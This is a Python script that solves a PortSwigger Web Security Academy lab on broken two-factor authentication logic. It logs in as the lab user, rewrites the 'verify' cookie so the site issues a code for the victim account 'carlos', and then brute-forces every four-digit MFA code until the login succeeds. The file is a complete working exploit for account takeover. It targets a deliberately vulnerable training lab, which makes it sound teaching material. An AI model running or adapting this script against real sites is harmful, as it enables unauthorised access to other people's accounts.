"""2FA broken logic.

Lab: https://portswigger.net/web-security/authentication/multi-factor/lab-2fa-broken-logic
"""

import re

import requests

BASE = "https://LAB-ID.web-security-academy.net"  # fill with your live lab URL
DOMAIN = BASE.split("//")[1]

session = requests.Session()


def csrf(html):
    m = re.search(r'name="csrf" value="([^"]+)"', html)
    assert m, "CSRF token not found"
    return m.group(1)


response_login_page = session.get(f"{BASE}/login")
response_login = session.post(
    f"{BASE}/login",
    data={
        "csrf": csrf(response_login_page.text),
        "username": "wiener",
        "password": "peter",
    },
    allow_redirects=False,
)
assert response_login.status_code == 302, (
    f"wiener login failed: {response_login.status_code}"
)

session.cookies.set("verify", "carlos", domain=DOMAIN)
session.get(f"{BASE}/login2")

for i in range(10_000):
    code = f"{i:04d}"
    response_verify = session.post(
        f"{BASE}/login2", data={"mfa-code": code}, allow_redirects=False
    )

    if response_verify.status_code == 302:
        print("Found: ", code, " -> ", response_verify.headers["Location"])
        print("Account: ", session.get(f"{BASE}/my-account").status_code)
        break

    if i % 500 == 0:
        print("...", code)
